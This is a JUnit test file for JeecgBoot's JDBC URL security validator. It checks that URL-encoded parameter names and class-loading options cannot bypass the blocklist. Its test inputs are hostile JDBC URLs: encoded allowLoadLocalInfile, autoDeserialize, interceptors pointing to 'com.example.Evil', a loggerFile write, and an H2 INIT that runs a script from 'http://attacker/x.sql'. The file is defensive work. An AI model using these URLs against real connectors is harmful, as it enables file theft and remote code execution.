package org.jeecg.test.security;

import org.jeecg.common.exception.JeecgBootException;
import org.jeecg.common.util.security.JdbcSecurityUtil;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Nested;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.extension.ExtendWith;

import static org.junit.jupiter.api.Assertions.assertDoesNotThrow;
import static org.junit.jupiter.api.Assertions.assertThrows;

/**
 * 【issues/9947】JdbcSecurityUtil 黑名单可被 URL 编码的参数名、propertiesTransform 绕过 — 单元测试
 *
 * 漏洞：Connector/J 解析 URL 时会先对参数名做一次 URL 解码，
 *      '%61llowLoadLocalInfile=true' 实际等价于 'allowLoadLocalInfile=true'，
 *      而原实现只在原始字符串上做 contains；另外 propertiesTransform 未列入黑名单。
 *
 * 修复：对原文及 URL 解码一次后的文本（均去除空白）做匹配，并补齐可按类名加载的参数。
 */
@ExtendWith(PrintTestResultExtension.class)
@DisplayName("issue#9947 JDBC URL 安全校验")
public class Issue9947_JdbcSecurityUtilTest {

    private static final String MYSQL_BASE = "jdbc:mysql://attacker:3306/test?";

    @Nested
    @DisplayName("URL 编码的参数名不再绕过")
    class EncodedParameterName {

        @Test
        @DisplayName("issue 复现用例：%61llowLoadLocalInfile=true 被拦截")
        void encodedAllowLoadLocalInfileBlocked() {
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "%61llowLoadLocalInfile=true"));
        }

        @Test
        @DisplayName("issue 复现用例：%61llowLoadLocalInfileInPath=/ 被拦截")
        void encodedAllowLoadLocalInfileInPathBlocked() {
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "%61llowLoadLocalInfileInPath=/"));
        }

        @Test
        @DisplayName("编码后的其他文件读取/反序列化参数同样被拦截")
        void encodedOtherDangerousParamsBlocked() {
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "%61llowUrlInLocalInfile=true"));
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "%61utoDeserialize=true"));
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "query%49nterceptors=com.example.Evil"));
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate("jdbc:postgresql://127.0.0.1:5432/test?%6coggerFile=/tmp/evil.log"));
        }

        @Test
        @DisplayName("编码后的参数名与原文大小写混合仍被拦截")
        void encodedParameterMixedCaseBlocked() {
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "%61LLOWloadlocalINFILE=true&useSSL=false"));
        }
    }

    @Nested
    @DisplayName("propertiesTransform 及其他类加载参数被拦截")
    class ClassLoadingParameters {

        @Test
        @DisplayName("issue 复现用例：propertiesTransform 被拦截")
        void propertiesTransformBlocked() {
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "propertiesTransform=com.example.Evil"));
        }

        @Test
        @DisplayName("编码后的 propertiesTransform 被拦截")
        void encodedPropertiesTransformBlocked() {
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "%70ropertiesTransform=com.example.Evil"));
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "properties%54ransform=com.example.Evil"));
        }

        @Test
        @DisplayName("其他可指定实现类的参数被拦截")
        void otherClassLoadingParamsBlocked() {
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "exceptionInterceptors=com.example.Evil"));
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "connectionLifecycleInterceptors=com.example.Evil"));
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "authenticationPlugins=com.example.Evil"));
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "defaultAuthenticationPlugin=com.example.Evil"));
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "profilerEventHandler=com.example.Evil"));
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "clientInfoProvider=com.example.Evil"));
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "logger=com.example.Evil"));
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "serverConfigCacheFactory=com.example.Evil"));
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "queryInfoCacheFactory=com.example.Evil"));
        }
    }

    @Nested
    @DisplayName("空白与非法转义处理")
    class Normalization {

        @Test
        @DisplayName("参数名两侧加空格或 URL 编码空格不能绕过")
        void whitespaceAroundAssignmentBlocked() {
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "allowLoadLocalInfile+%3dtrue"));
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "propertiesTransform%20=%20com.example.Evil"));
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate("jdbc:h2:mem:test;INIT%20=%20RUNSCRIPT FROM 'http://attacker/x.sql'"));
        }

        @Test
        @DisplayName("同一 URL 中混有非法 % 转义时，其余合法的编码参数仍会被检查")
        void invalidEscapeDoesNotDisableDecoding() {
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "x=%zz&%61llowLoadLocalInfile=true"));
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "x=%&%70ropertiesTransform=com.example.Evil"));
        }

        @Test
        @DisplayName("普通参数值中的百分号转义不影响正常 URL")
        void benignPercentEncodedValueAllowed() {
            assertDoesNotThrow(() -> JdbcSecurityUtil.validate(
                    "jdbc:mysql://127.0.0.1:3306/jeecg?useUnicode=true&characterEncoding=UTF-8"
                            + "&serverTimezone=Asia%2FShanghai&useSSL=false&allowPublicKeyRetrieval=true"));
            assertDoesNotThrow(() -> JdbcSecurityUtil.validate(
                    "jdbc:postgresql://127.0.0.1:5432/jeecg?currentSchema=public&connectTimeout=5"));
        }
    }

    @Nested
    @DisplayName("回归：原有黑名单仍然生效")
    class Regression {

        @Test
        @DisplayName("明文危险参数、H2 INIT、Calcite 协议仍被拦截")
        void existingBlocklistStillWorks() {
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate(MYSQL_BASE + "allowLoadLocalInfile=true"));
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate("jdbc:h2:mem:test;INIT=RUNSCRIPT FROM 'http://attacker/x.sql'"));
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate("jdbc:calcite:model=inline:{\"version\":\"1.0\"}"));
            assertThrows(JeecgBootException.class,
                    () -> JdbcSecurityUtil.validate("jdbc:postgresql://127.0.0.1:5432/test?loggerFile=/tmp/evil.log"));
        }

        @Test
        @DisplayName("空 URL 与常见国产数据库 URL 继续放行")
        void benignUrlsAllowed() {
            assertDoesNotThrow(() -> JdbcSecurityUtil.validate(null));
            assertDoesNotThrow(() -> JdbcSecurityUtil.validate(""));
            assertDoesNotThrow(() -> JdbcSecurityUtil.validate("jdbc:oracle:thin:@127.0.0.1:1521:orcl"));
            assertDoesNotThrow(() -> JdbcSecurityUtil.validate("jdbc:dm://127.0.0.1:5236"));
            assertDoesNotThrow(() -> JdbcSecurityUtil.validate("jdbc:mysql://127.0.0.1:3306/jeecg?useSSL=false"));
        }
    }
}
